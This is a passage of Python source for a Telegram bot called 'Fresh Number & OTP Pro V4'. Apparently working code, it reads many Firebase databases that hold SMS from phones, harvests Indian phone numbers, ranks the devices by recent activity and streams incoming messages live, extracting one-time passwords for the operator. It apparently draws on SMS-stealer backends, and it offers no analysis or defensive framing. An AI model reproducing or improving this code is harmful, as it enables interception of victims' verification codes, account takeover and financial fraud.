                badge = f"🟢 Online (SMS {int(diff_sec)}s ago)"
            elif diff_sec <= 3600:
                online = True
                badge = f"🟡 Active ({int(diff_sec / 60)}m ago)"
            elif diff_sec <= 86400:
                online = client_online
                badge = f"🟠 {'Online / ' if client_online else ''}Idle ({int(diff_sec / 3600)}h ago)"
            else:
                online = client_online
                badge = "🟢 Online (Client)" if client_online else "🔴 Stale (>24h)"
        elif client_online:
            online = True
            badge = "🟢 Online (Client)"

        return {
            "online": online,
            "badge": badge,
            "last_ts": last_ts,
            "battery": battery,
            "model": model,
            "msg_count": msg_count,
        }

    async def inspect_candidate_device(self, dev: Dict[str, Any], enforce_filters: bool = True) -> Tuple[Optional[Dict[str, Any]], str]:
        """Single fast concurrent pass fetching messages + client metadata together."""
        panel_entry = dev["panel_entry"]
        base, key = _parse_panel_entry(panel_entry)
        cid = dev["cid"]
        sp_hint = dev.get("sms_subpath") or PANEL_SUBPATH_CACHE.get(base)
        rk_hint = dev.get("root_key")

        msgs_task = self._detect_sms_subpath_and_messages(base, key, cid, hint=sp_hint)
        client_task = self._fetch_client_record(base, key, cid, root_hint=rk_hint)
        (used_sp, msgs_raw), cdata = await asyncio.gather(msgs_task, client_task)

        parsed_msgs = parse_messages_list(msgs_raw) if msgs_raw else []

        # Resolve genuine 10-digit Indian phone
        phone = dev.get("phone")
        if not phone and isinstance(cdata, dict):
            phone = extract_phone_from_client_dict(cdata)
        if not phone and msgs_raw:
            phone = extract_phone_from_messages(msgs_raw)

        if not phone or len(phone) != 10 or phone[0] not in "6789":
            return None, "No Phone"

        with DATA_LOCK:
            if phone in USED_NUMBERS:
                return None, "Used"

        vitality = self._build_vitality(parsed_msgs, cdata)
        if STORE.get("online_only", False) and not vitality["online"]:
            return None, "Offline"

        if enforce_filters:
            passed, reason = evaluate_device_filters(parsed_msgs)
            if not passed:
                STATS["filtered_out"] += 1
                return None, reason
            STATS["filter_hits"] += 1

        enriched = {
            "panel": base,
            "panel_entry": panel_entry,
            "cid": cid,
            "phone": phone,
            "sms_subpath": used_sp,
            "root_key": rk_hint or "clients",
            "last_msg_ts": vitality["last_ts"] or dev.get("last_msg_ts", 0),
            "sms_count": vitality["msg_count"] or dev.get("sms_count", 0),
            "vitality": vitality,
        }
        return enriched, "OK"

    async def check_device_vitality(self, panel_entry: str, cid: str, sp_hint: Optional[str] = None) -> Dict[str, Any]:
        base, key = _parse_panel_entry(panel_entry)
        (_, msgs_raw), cdata = await asyncio.gather(
            self._detect_sms_subpath_and_messages(base, key, cid, hint=sp_hint or PANEL_SUBPATH_CACHE.get(base)),
            self._fetch_client_record(base, key, cid)
        )
        parsed = parse_messages_list(msgs_raw) if msgs_raw else []
        return self._build_vitality(parsed, cdata)

    async def fetch_latest_5_messages(self, panel_entry: str, cid: str, phone: str, sp_hint: Optional[str] = None) -> str:
        base, key = _parse_panel_entry(panel_entry)
        sp, msgs_raw = await self._detect_sms_subpath_and_messages(base, key, cid, hint=sp_hint or PANEL_SUBPATH_CACHE.get(base))
        if not msgs_raw:
            return f"📭 Inbox is empty on device <code>{html.escape(cid)}</code>."

        parsed = parse_messages_list(msgs_raw)
        if not parsed:
            return f"📭 Inbox is empty on device <code>{html.escape(cid)}</code>."

        top5 = parsed[:5]
        latest_ts = top5[0][0]
        rel_time, exact_time = format_msg_time(latest_ts)

        out = [
            f"📩 <b>LATEST SMS FOR</b> <code>{html.escape(phone)}</code>",
            "━━━━━━━━━━━━━━━━━━━━━━",
            f"🕒 <b>LATEST ARRIVED:</b> <code>{exact_time} ({rel_time})</code>",
            f"📂 <b>Subpath:</b> <code>/{html.escape(sp)}</code>",
            "━━━━━━━━━━━━━━━━━━━━━━\n",
        ]
        for i, (ts_val, _, sender, body, m) in enumerate(top5, 1):
            dtime = str(m.get("dateTime") or "")
            if not dtime and ts_val > 0:
                dtime = time.strftime("%d-%b %I:%M %p", time.localtime(ts_val / 1000.0))
            otp = extract_otp(body)
            otp_line = f"\n🔑 <b>Extracted OTP:</b> <code>{html.escape(otp)}</code>" if otp else ""
            out.append(
                f"<b>{i}. [{html.escape(sender)}]</b> <i>({html.escape(dtime)})</i>\n"
                f"💬 {html.escape(body)}{otp_line}\n"
            )
        out.append("━━━━━━━━━━━━━━━━━━━━━━")
        return "\n".join(out)

    async def scan_and_rank_all_devices(self, notify_chat: Optional[int] = None) -> List[Dict[str, Any]]:
        global IS_SCANNING, LAST_SCAN_TIME, LAST_SCAN_DURATION, RANKED_DEVICES
        if IS_SCANNING:
            return RANKED_DEVICES

        IS_SCANNING = True
        t0 = time.time()
        add_to_queue("🔍 Multi-root rank sweep start ho raha hai...")
        try:
            with DATA_LOCK:
                panels = list(STORE.get("panels", []))
                used_snapshot = set(USED_NUMBERS)
            concurrency = max(50, int(STORE.get("concurrency", 250)))
            max_devs = max(20, int(STORE.get("max_devs_per_panel", 120)))
            recency_h = max(1, int(STORE.get("recency_hours", 72)))
            cutoff_ms = (time.time() * 1000.0) - (recency_h * 3600.0 * 1000.0)
            sem = asyncio.Semaphore(concurrency)

            # 1. Seed from devs.json if exists
            seeded: List[Dict[str, Any]] = []
            if os.path.exists(DEVS_FILE):
                try:
                    with open(DEVS_FILE, "r", encoding="utf-8", errors="ignore") as f:
                        cached_devs = json.load(f)
                    if isinstance(cached_devs, list):
                        for d in cached_devs:
                            if not isinstance(d, dict):
                                continue
                            p = clean_phone(d.get("phone"))
                            cid = d.get("cid")
                            fb = d.get("fb") or d.get("panel")
                            if p and cid and fb and p not in used_snapshot:
                                base = fb.rstrip("/")
                                seeded.append({
                                    "panel": base,
                                    "panel_entry": base,
                                    "cid": str(cid),
                                    "phone": p,
                                    "last_msg_ts": int(d.get("last_ts", 0) or 0),
                                    "sms_count": 10,
                                })
                except Exception:
                    pass

            async def inspect_panel(panel_entry: str) -> List[Dict[str, Any]]:
                base, key = _parse_panel_entry(panel_entry)
                async with sem:
                    try:
                        # Discover sms subpath first (messages or sms/inbox)
                        active_sp = PANEL_SUBPATH_CACHE.get(base)
                        msg_tree = None
                        if active_sp:
                            st, data = await self._fb_get_json(_fb_url(base, f"{active_sp}.json", key, "shallow=true"), 3.0)
                            if st == 200 and isinstance(data, dict) and data:
                                msg_tree = data
                        if msg_tree is None:
                            for sp in ("messages", "sms", "inbox"):
                                st, data = await self._fb_get_json(_fb_url(base, f"{sp}.json", key, "shallow=true"), 3.0)
                                if st == 200 and isinstance(data, dict) and data:
                                    active_sp = sp
                                    PANEL_SUBPATH_CACHE[base] = sp
                                    msg_tree = data
                                    break

                        # Also discover client tree if msg_tree absent or to prioritize recent/online cids
                        cids: List[str] = []
                        root_hint = "clients"
                        if isinstance(msg_tree, dict) and msg_tree:
                            cids = list(msg_tree.keys())
                        else:
                            for rk in ROOT_KEYS[:4]:
                                st, rdata = await self._fb_get_json(_fb_url(base, f"{rk}.json", key, "shallow=true"), 3.0)
                                if st == 200 and isinstance(rdata, dict) and rdata:
                                    root_hint = rk
                                    cids = list(rdata.keys())
                                    break

                        if not cids:
                            return []

                        target_sp = active_sp or "messages"

                        async def inspect_cid(cid: str) -> Optional[Dict[str, Any]]:
                            st, mdata = await self._fb_get_json(_fb_url(base, f"{target_sp}/{cid}.json", key, "shallow=true"), 2.2)
                            if st == 200 and isinstance(mdata, dict) and mdata:
                                int_keys = [int(k) for k in mdata.keys() if k.isdigit()]
                                if int_keys:
                                    max_ts = max(int_keys)
                                    if max_ts < 10000000000:
                                        max_ts *= 1000
                                    if max_ts >= cutoff_ms:
                                        return {
                                            "panel": base,
                                            "panel_entry": panel_entry,
                                            "cid": str(cid),
                                            "sms_subpath": target_sp,
                                            "root_key": root_hint,
                                            "last_msg_ts": max_ts,
                                            "sms_count": len(int_keys),
                                        }
                            return None

                        dev_results = await asyncio.gather(
                            *[inspect_cid(str(c)) for c in cids[:max_devs]],
                            return_exceptions=True
                        )
                        return [x for x in dev_results if isinstance(x, dict)]
                    except Exception:
                        return []

            res_lists = await asyncio.gather(*[inspect_panel(p) for p in panels], return_exceptions=True)
            flat: List[Dict[str, Any]] = []
            for lst in res_lists:
                if isinstance(lst, list):
                    flat.extend(lst)

            combined = flat + seeded
            seen_keys = set()
            deduped = []
            for d in combined:
                uk = f"{d['panel']}_{d['cid']}"
                if uk not in seen_keys:
                    seen_keys.add(uk)
                    deduped.append(d)

            deduped.sort(key=lambda x: x.get("last_msg_ts", 0), reverse=True)
            with DATA_LOCK:
                RANKED_DEVICES = deduped
            LAST_SCAN_TIME = time.time()
            LAST_SCAN_DURATION = round(LAST_SCAN_TIME - t0, 2)
            STATS["scans_completed"] += 1
            add_to_queue(f"✅ Sweep done in {LAST_SCAN_DURATION}s — {len(deduped)} active devices ranked!")

            if notify_chat:
                safe_send_message(
                    notify_chat,
                    f"✅ <b>Rank Sweep Complete!</b>\n\n"
                    f"📂 <b>Panels Scanned:</b> <code>{len(panels)}</code>\n"
                    f"🏆 <b>Active Devices Ranked:</b> <code>{len(deduped)}</code>\n"
                    f"⏱ <b>Sweep Time:</b> <code>{LAST_SCAN_DURATION}s</code>",
                    parse_mode="HTML",
                    reply_markup=get_main_menu_keyboard()
                )
            return deduped
        finally:
            IS_SCANNING = False

    async def background_prewarmer(self):
        await asyncio.sleep(1.5)
        while True:
            try:
                if STORE.get("auto_prewarm", True):
                    target_size = max(3, int(STORE.get("prewarm_target", 15)))
                    with DATA_LOCK:
                        curr_len = len(PREWARMED_QUEUE)
                        ranked_len = len(RANKED_DEVICES)
                        panels_cnt = len(STORE.get("panels", []))

                    if curr_len < target_size and panels_cnt > 0:
                        if ranked_len == 0 and not IS_SCANNING:
                            await self.scan_and_rank_all_devices()

                        # Concurrent batch inspection (10 devices at once!)
                        while True:
                            with DATA_LOCK:
                                if len(PREWARMED_QUEUE) >= target_size or not RANKED_DEVICES:
                                    break
                                batch = [RANKED_DEVICES.pop(0) for _ in range(min(10, len(RANKED_DEVICES)))]

                            results = await asyncio.gather(
                                *[self.inspect_candidate_device(d, enforce_filters=True) for d in batch],
                                return_exceptions=True
                            )
                            added_now = 0
                            for res in results:
                                if not isinstance(res, tuple):
                                    continue
                                enriched, _ = res
                                if not enriched:
                                    continue
                                with DATA_LOCK:
                                    if enriched["phone"] in USED_NUMBERS:
                                        continue
                                    if any(q["phone"] == enriched["phone"] for q in PREWARMED_QUEUE):
                                        continue
                                    if len(PREWARMED_QUEUE) < target_size + 5:
                                        PREWARMED_QUEUE.append(enriched)
                                        STATS["prewarmed_total"] += 1
                                        added_now += 1
                            if added_now > 0:
                                add_to_queue(f"⚡ Prewarmed +{added_now} fresh numbers (Buffer: {len(PREWARMED_QUEUE)}/{target_size})")
                            await asyncio.sleep(0.15)

                await asyncio.sleep(2.5)
            except asyncio.CancelledError:
                break
            except Exception as e:
                logger.debug(f"Prewarmer notice: {e}")
                await asyncio.sleep(4.0)

    async def stream_device_otps(self, target: Dict[str, Any], tid: str, chat_id: int):
        phone = target["phone"]
        cid = target["cid"]
        panel_entry = target.get("panel_entry") or target["panel"]
        base, key = _parse_panel_entry(panel_entry)
        sp_hint = target.get("sms_subpath") or PANEL_SUBPATH_CACHE.get(base) or "messages"

        persist_used_number(phone)
        seen_mids: Set[str] = set()

        # Seed existing mids
        sp, init_data = await self._detect_sms_subpath_and_messages(base, key, cid, hint=sp_hint)
        if isinstance(init_data, dict):
            seen_mids.update(str(k) for k in init_data.keys())
        elif isinstance(init_data, list):
            seen_mids.update(str(i) for i in range(len(init_data)))

        add_to_queue(f"📡 Live stream ON for +91{phone} (/{sp})")

        try:
            while True:
                await asyncio.sleep(1.0)
                st, data = await self._fb_get_json(_fb_url(base, f"{sp}/{cid}.json", key), 3.0)
                if st != 200 or not data:
                    continue

                items = data.items() if isinstance(data, dict) else [(str(idx), v) for idx, v in enumerate(data) if v is not None]
                for mid, mdata in items:
                    mid_s = str(mid)
                    if mid_s in seen_mids:
                        continue
                    seen_mids.add(mid_s)
                    if not isinstance(mdata, dict):
                        continue

                    txt = str(mdata.get("message") or mdata.get("body") or mdata.get("text") or mdata.get("content") or "").strip()
                    sender = str(mdata.get("sender") or mdata.get("from") or mdata.get("address") or "UNKNOWN").strip()
                    if not txt:
                        continue

                    otp = extract_otp(txt)
                    now_str = datetime.now().strftime("%I:%M:%S %p")
                    STATS["live_sms"] += 1
                    if otp:
                        STATS["live_otps"] += 1
                    if tid in ACTIVE_STREAMS:
                        ACTIVE_STREAMS[tid]["hits"] += 1

                    add_to_queue(f"🔥 LIVE SMS on {phone} [{sender}]: {otp or txt[:32]}")

                    alert_text = (
                        f"🔥 <b>INCOMING LIVE OTP / SMS!</b>\n"
                        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                        f"📱 <b>Phone:</b> <code>{html.escape(phone)}</code> <i>(Tap to Copy)</i>\n"
                        f"🏢 <b>Sender:</b> <code>{html.escape(sender)}</code>\n"
                        f"🕒 <b>Arrived At:</b> <code>{now_str}</code>\n"
                    )
                    if otp:
                        alert_text += f"\n🔑 <b>LIVE OTP:</b> <code>{html.escape(otp)}</code>\n"
                    alert_text += (
                        f"\n💬 <b>Content:</b>\n"
                        f"<blockquote>{html.escape(txt)}</blockquote>\n"
                        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
                    )

                    kb = types.InlineKeyboardMarkup(row_width=2)
                    kb.add(
                        ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"),
                        ib("💓 Live Health", f"check:{tid}", "primary")
                    )
                    kb.add(
                        ib("🔄 Next Fresh Number", "extract_fresh", "success"),
                        ib("⏹ Stop This Stream", f"stop_one:{tid}", "danger")
                    )
                    safe_send_message(chat_id, alert_text, parse_mode="HTML", reply_markup=kb)
        except asyncio.CancelledError:
            add_to_queue(f"⏹ Stream stopped for +91{phone}")
            raise
        finally:
            ACTIVE_STREAMS.pop(tid, None)

    async def lookup_phone_across_panels(self, phone: str) -> Optional[Dict[str, Any]]:
        # Check Claimed, Prewarmed, Ranked, then devs.json cache
        with DATA_LOCK:
            for pool in (CLAIMED_POOL, PREWARMED_QUEUE, RANKED_DEVICES):
                for item in pool:
                    if item.get("phone") == phone:
                        return dict(item)
        if os.path.exists(DEVS_FILE):
            try:
                with open(DEVS_FILE, "r", encoding="utf-8", errors="ignore") as f:
                    cached = json.load(f)
                if isinstance(cached, list):
                    for d in cached:
                        if clean_phone(d.get("phone")) == phone and d.get("cid") and (d.get("fb") or d.get("panel")):
                            base = str(d.get("fb") or d.get("panel")).rstrip("/")
                            return {
                                "panel": base,
                                "panel_entry": base,
                                "cid": str(d["cid"]),
                                "phone": phone,
                                "last_msg_ts": int(d.get("last_ts", 0) or 0),
                                "sms_count": 10,
                            }
            except Exception:
                pass
        return None


def _run_async(coro, timeout=30):
    if ENGINE_LOOP is None:
        raise RuntimeError("Async engine loop not running")
    fut = asyncio.run_coroutine_threadsafe(coro, ENGINE_LOOP)
    return fut.result(timeout=timeout)


def _fire_async(coro):
    if ENGINE_LOOP is None:
        return None
    return asyncio.run_coroutine_threadsafe(coro, ENGINE_LOOP)


def start_engine_loop():
    global ENGINE_LOOP, ENGINE_THREAD, ENGINE_INSTANCE
    if ENGINE_THREAD and ENGINE_THREAD.is_alive():
        return
    ready = threading.Event()

    def _runner():
        global ENGINE_LOOP, ENGINE_INSTANCE
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        ENGINE_LOOP = loop
        ENGINE_INSTANCE = FreshEngine()
        loop.create_task(ENGINE_INSTANCE.background_prewarmer())
        ready.set()
        loop.run_forever()

    ENGINE_THREAD = threading.Thread(target=_runner, daemon=True)
    ENGINE_THREAD.start()
    ready.wait(timeout=5)


# ─── UI BUILDERS ─────────────────────────────────────────────────────────────
def get_reply_keyboard() -> types.ReplyKeyboardMarkup:
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    markup.add(
        types.KeyboardButton("⚡ Extract Number"),
        types.KeyboardButton("📡 Live Radar")
    )
    markup.add(
        types.KeyboardButton("🎯 Filter Rules"),
        types.KeyboardButton("📋 Claimed Pool")
    )
    markup.add(
        types.KeyboardButton("➕ Add Panels"),
        types.KeyboardButton("🏠 Main Menu")
    )
    return markup


def get_main_menu_text() -> str:
    with DATA_LOCK:
        panels_cnt = len(STORE.get("panels", []))
        prewarm_cnt = len(PREWARMED_QUEUE)
        prewarm_target = STORE.get("prewarm_target", 15)
        ranked_cnt = len(RANKED_DEVICES)
        claimed_cnt = len(CLAIMED_POOL)
        used_cnt = len(USED_NUMBERS)
        bb_on = STORE.get("bigbon_filter", False)
        custom_active = sum(1 for r in STORE.get("custom_filters", []) if r.get("enabled", True))
        custom_total = len(STORE.get("custom_filters", []))

    streams_cnt = len(ACTIVE_STREAMS)
    stream_lbl = f"🔥 {streams_cnt} Live Stream(s)" if streams_cnt else "⚪ Idle"
    scan_lbl = "🔄 Scanning..." if IS_SCANNING else ("🟢 Engine Ready" if prewarm_cnt > 0 or ranked_cnt > 0 else "🟡 Standby")
    flt_summary = get_active_filters_summary()

    return (
        "📱 <b>FRESH NUMBER &amp; OTP PRO V4</b> ⚡\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⚙️ <b>Engine Status:</b> {scan_lbl}\n"
        f"⚡ <b>Instant Buffer:</b> <code>{prewarm_cnt}/{prewarm_target} Ready (&lt;50ms)</code>\n"
        f"🏆 <b>Ranked Pool:</b> <code>{ranked_cnt}</code> | 📂 <b>Panels:</b> <code>{panels_cnt}</code>\n"
        f"📡 <b>Active Streams:</b> {stream_lbl}\n"
        f"🎯 <b>Filters ({custom_active}/{custom_total} Rules | Bigbon {'ON' if bb_on else 'OFF'}):</b>\n"
        f"   <i>{flt_summary}</i>\n"
        f"📋 <b>Claimed:</b> <code>{claimed_cnt}</code> | 🚫 <b>Used:</b> <code>{used_cnt}</code> | 🧹 <b>Filtered Out:</b> <code>{STATS['filtered_out']}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "👇 <b>Neeche buttons se control karein:</b>\n\n"
        "💡 <i>Tip: Direct <code>.txt/.json</code> file ya Firebase links bhej kar panels add karein, ya 10-digit number bhej kar direct lookup karein!</i>"
    )


def get_main_menu_keyboard() -> types.InlineKeyboardMarkup:
    kb = types.InlineKeyboardMarkup(row_width=2)
    with DATA_LOCK:
        prewarm_cnt = len(PREWARMED_QUEUE)
        panels_cnt = len(STORE.get("panels", []))
        claimed_cnt = len(CLAIMED_POOL)
        used_cnt = len(USED_NUMBERS)
        custom_active = sum(1 for r in STORE.get("custom_filters", []) if r.get("enabled", True))
        bb_on = STORE.get("bigbon_filter", False)

    ready_tag = f" ({prewarm_cnt} Ready)" if prewarm_cnt > 0 else ""
    kb.add(
        ib(f"⚡ Extract Fresh Number{ready_tag}", "extract_fresh", "success"),
        ib("📡 Live Radar", "live_radar", "primary")
    )
    kb.add(
        ib(f"🎯 Filter Rules ({custom_active}{' + BB' if bb_on else ''})", "filter_menu", "primary"),
        ib(f"📋 Claimed Pool ({claimed_cnt})", "menu_claimed", "primary")
    )
    kb.add(
        ib("➕ Add Panel / File", "add_panel", "success"),
        ib(f"📂 Panels ({panels_cnt})", "view_panels", "primary")
    )
    kb.add(
        ib("🏆 Live Rank Top 10", "live_rank", "primary"),
        ib("🔄 Re-Scan Now", "rescan_now", "success")
    )
    if ACTIVE_STREAMS:
        kb.add(
            ib(f"⏹ Stop Streams ({len(ACTIVE_STREAMS)})", "stop_all_streams", "danger"),
            ib("⚙️ Engine Settings", "settings_menu", "primary")
        )
    else:
        kb.add(
            ib("⚙️ Engine Settings", "settings_menu", "primary"),
            ib(f"🗑 Clear Used ({used_cnt})", "clear_used", "danger")
        )
    return kb


def send_or_edit_main_menu(chat_id: int, message_id: Optional[int] = None):
    safe_edit_or_send(chat_id, message_id, get_main_menu_text(), reply_markup=get_main_menu_keyboard())


def generate_live_radar_text() -> str:
    with DATA_LOCK:
        panels_cnt = len(STORE.get("panels", []))
        prewarm_cnt = len(PREWARMED_QUEUE)
        prewarm_target = STORE.get("prewarm_target", 15)
        ranked_cnt = len(RANKED_DEVICES)
        used_cnt = len(USED_NUMBERS)

    with LIVE_LOCK:
        logs = list(LIVE_QUEUE[-8:])
    log_text = "\n".join(html.escape(l) for l in logs) if logs else "⚡ Engine ready, pre-warming fresh numbers..."

    stream_lines = []
    for tid, sinfo in list(ACTIVE_STREAMS.items())[:5]:
        t = sinfo["target"]
        age = int(time.time() - sinfo["started_at"])
        stream_lines.append(f"• <code>{html.escape(t['phone'])}</code> ({sinfo['hits']} hits, {age}s)")
    stream_block = "\n".join(stream_lines) if stream_lines else "<i>No active OTP stream running</i>"

    return (
        "┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓\n"
        "   📡 <b>FRESH OTP LIVE RADAR PRO</b> ⚡\n"
        "┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛\n"
        f"• ⚡ <b>Instant Buffer:</b> <code>{prewarm_cnt}/{prewarm_target}</code> | 🏆 <b>Ranked:</b> <code>{ranked_cnt}</code>\n"
        f"• 📂 <b>Panels:</b> <code>{panels_cnt}</code> | ⏱ <b>Last Sweep:</b> <code>{LAST_SCAN_DURATION}s</code>\n"
        f"• 📱 <b>Dispensed:</b> <code>{STATS['dispensed']}</code> | 🧹 <b>Filtered Out:</b> <code>{STATS['filtered_out']}</code>\n"
        f"• 🔑 <b>Live OTPs:</b> <b>{STATS['live_otps']}</b> | 💬 <b>SMS:</b> <code>{STATS['live_sms']}</code> | 🚫 <b>Used:</b> <code>{used_cnt}</code>\n"
        f"• 🎯 <b>Active Filters:</b> <i>{get_active_filters_summary()}</i>\n\n"
        f"📡 <b>ACTIVE STREAMS ({len(ACTIVE_STREAMS)}):</b>\n{stream_block}\n\n"
        f"📋 <b>LIVE ENGINE LOGS:</b>\n"
        f"<blockquote>{log_text}</blockquote>"
    )


def send_live_radar_message(chat_id: int, message_id: Optional[int] = None):
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib("⚡ Extract Number", "extract_fresh", "success"),
        ib("🔄 Refresh Radar", "live_radar", "primary")
    )
    if ACTIVE_STREAMS:
        kb.add(
            ib("⏹ Stop All Streams", "stop_all_streams", "danger"),
            ib("🏠 Main Menu", "main_menu", "primary")
        )
    else:
        kb.add(
            ib("🎯 Filter Rules", "filter_menu", "primary"),
            ib("🏠 Main Menu", "main_menu", "primary")
        )
    safe_edit_or_send(chat_id, message_id, generate_live_radar_text(), reply_markup=kb)


def send_filter_menu_message(chat_id: int, message_id: Optional[int] = None):
    with DATA_LOCK:
        bb_on = STORE.get("bigbon_filter", False)
        rules = [dict(r) for r in STORE.get("custom_filters", [])]

    lines = [
        "🎯 <b>SENDER &amp; MESSAGE FILTER ENGINE</b>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        f"🟢 <b>Bigbon Preset (7D BGCity Exclude):</b> {'🟢 ON' if bb_on else '⚪ OFF'}",
        f"📋 <b>Custom Rules:</b> <code>{len(rules)}</code> | 🧹 <b>Blocked Total:</b> <code>{STATS['filtered_out']}</code>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n",
    ]
    if rules:
        for i, r in enumerate(rules, 1):
            st_icon = "🟢" if r.get("enabled", True) else "⚪"
            mode_badge = "🚫 EXCLUDE" if r.get("mode", "exclude") == "exclude" else "✅ ONLY MATCH"
            s_val = html.escape(str(r.get("sender") or "*"))
            m_val = html.escape(str(r.get("msg") or "*"))
            lines.append(
                f"<b>{i}. {st_icon} {html.escape(r.get('name', 'Rule'))}</b> [{mode_badge}]\n"
                f"   🏢 Sender: <code>{s_val}</code> | 💬 Msg: <code>{m_val}</code>"
            )
    else:
        lines.append(
            "<i>Koi custom rule set nahi hai.</i>\n"
            "• <b>➕ Add Sender+Msg Filter</b> dabakar apna sender aur message keyword set karein — bot automatic us type ke numbers ko filter kar dega!"
        )

    lines.append("\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib("➕ Add Sender+Msg Filter", "add_filter_wizard", "success"),
        ib("🟢 Bigbon: ON" if bb_on else "⚪ Bigbon: OFF", "toggle_bigbon", "success" if bb_on else "primary")
    )
    for idx, r in enumerate(rules[:8]):
        rid = r["id"]
        st_icon = "🟢" if r.get("enabled", True) else "⚪"
        short_name = (r.get("name") or f"Rule {idx+1}")[:18]
        kb.add(
            ib(f"{st_icon} {short_name}", f"toggle_rule:{rid}", "primary"),
            ib(f"🗑 Delete #{idx+1}", f"del_rule:{rid}", "danger")
        )
    kb.add(
        ib("🔍 Test Active Filters", "test_filters_now", "primary"),
        ib("🏠 Main Menu", "main_menu", "primary")
    )
    safe_edit_or_send(chat_id, message_id, "\n".join(lines), reply_markup=kb)


def send_settings_menu(chat_id: int, message_id: Optional[int] = None):
    with DATA_LOCK:
        prewarm_t = STORE.get("prewarm_target", 15)
        conc = STORE.get("concurrency", 250)
        max_devs = STORE.get("max_devs_per_panel", 120)
        rec_h = STORE.get("recency_hours", 72)
        online_only = STORE.get("online_only", False)
        multi_s = STORE.get("multi_stream", True)
        auto_pw = STORE.get("auto_prewarm", True)

    txt = (
        "⚙️ <b>ENGINE PERFORMANCE SETTINGS</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⚡ <b>Prewarm Buffer Size:</b> <code>{prewarm_t} numbers</code>\n"
        f"🚀 <b>Async Concurrency:</b> <code>{conc}</code>\n"
        f"📱 <b>Max Devices / Panel:</b> <code>{max_devs}</code>\n"
        f"🕒 <b>Recency Lookback:</b> <code>{rec_h}h</code>\n"
        f"💓 <b>Online Only Gate:</b> {'🟢 ON' if online_only else '⚪ OFF'}\n"
        f"🔀 <b>Multi-Stream Mode:</b> {'🟢 ON' if multi_s else '⚪ OFF'}\n"
        f"🔁 <b>Auto Prewarmer:</b> {'🟢 ON' if auto_pw else '⚪ OFF'}\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    )
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib(f"⚡ Buffer: {prewarm_t}", "cycle_prewarm_target", "primary"),
        ib(f"📱 Devs/Panel: {max_devs}", "cycle_max_devs", "primary")
    )
    kb.add(
        ib(f"🚀 Conc: {conc}", "cycle_concurrency", "primary"),
        ib(f"🕒 Lookback: {rec_h}h", "cycle_recency", "primary")
    )
    kb.add(
        ib("💓 Online Only: ON" if online_only else "💓 Online Only: OFF", "toggle_online_only", "success" if online_only else "primary"),
        ib("🔀 Multi-Stream: ON" if multi_s else "🔀 Multi-Stream: OFF", "toggle_multi_stream", "success" if multi_s else "primary")
    )
    kb.add(
        ib("🔁 Auto Prewarm: ON" if auto_pw else "🔁 Auto Prewarm: OFF", "toggle_auto_prewarm", "success" if auto_pw else "danger"),
        ib("🏠 Main Menu", "main_menu", "primary")
    )
    safe_edit_or_send(chat_id, message_id, txt, reply_markup=kb)


def send_panels_list_message(chat_id: int, message_id: Optional[int] = None):
    with DATA_LOCK:
        panels = list(STORE.get("panels", []))
    total = len(panels)
    if total == 0:
        kb = types.InlineKeyboardMarkup()
        kb.add(ib("➕ Add Panel", "add_panel", "success"), ib("🏠 Main Menu", "main_menu", "primary"))
        safe_edit_or_send(chat_id, message_id, "📂 <b>No panels loaded yet.</b>", reply_markup=kb)
        return

    shown = panels[:25]
    txt = f"📂 <b>Loaded Firebase Panels ({total}):</b>\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
    for idx, p in enumerate(shown, 1):
        masked = p.split("|||")[0] + (" [KEY]" if "|||" in p else "")
        txt += f"<b>{idx}.</b> <code>{html.escape(masked)}</code>\n"
    if total > 25:
        txt += f"\n<i>...aur {total - 25} panels loaded hain.</i>"

    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(ib("➕ Add More", "add_panel", "success"), ib("🗑 Clear All Panels", "clear_panels_prompt", "danger"))
    kb.add(ib("🔄 Re-Scan Now", "rescan_now", "primary"), ib("🏠 Main Menu", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, txt, reply_markup=kb)


def send_claimed_menu(chat_id: int, message_id: Optional[int] = None):
    with DATA_LOCK:
        claimed = list(CLAIMED_POOL[:15])
    if not claimed:
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(ib("⚡ Extract Fresh Number", "extract_fresh", "success"), ib("🏠 Main Menu", "main_menu", "primary"))
        safe_edit_or_send(
            chat_id, message_id,
            "📋 <b>MY CLAIMED NUMBERS</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "Abhi tak koi number claim nahi kiya hai.\n"
            "Tap <b>⚡ Extract Fresh Number</b>!",
            reply_markup=kb
        )
        return

    lines = [
        f"📋 <b>MY CLAIMED NUMBERS ({len(CLAIMED_POOL)})</b>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        "Select any number to check live vitality or stream OTP:\n",
    ]
    kb = types.InlineKeyboardMarkup(row_width=2)
    for i, c in enumerate(claimed, 1):
        p = c["phone"]
        v = c.get("vitality", {})
        badge = v.get("badge", "🟢 Active")
        cmin = int(max(0, time.time() - c.get("claimed_at", time.time())) / 60)
        cstr = f"{cmin}m ago" if cmin > 0 else "just now"
        lines.append(f"<b>{i}.</b> <code>{p}</code> — {badge} <i>({cstr})</i>")
        tid = register_target(c)
        kb.add(
            ib(f"📱 {p}", f"manage:{tid}", "primary"),
            ib("⚡ Stream OTP", f"stream:{tid}", "success")
        )

    lines.append("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    kb.add(ib("🔄 Refresh All Status", "refresh_claimed", "primary"), ib("⚡ Extract New", "extract_fresh", "success"))
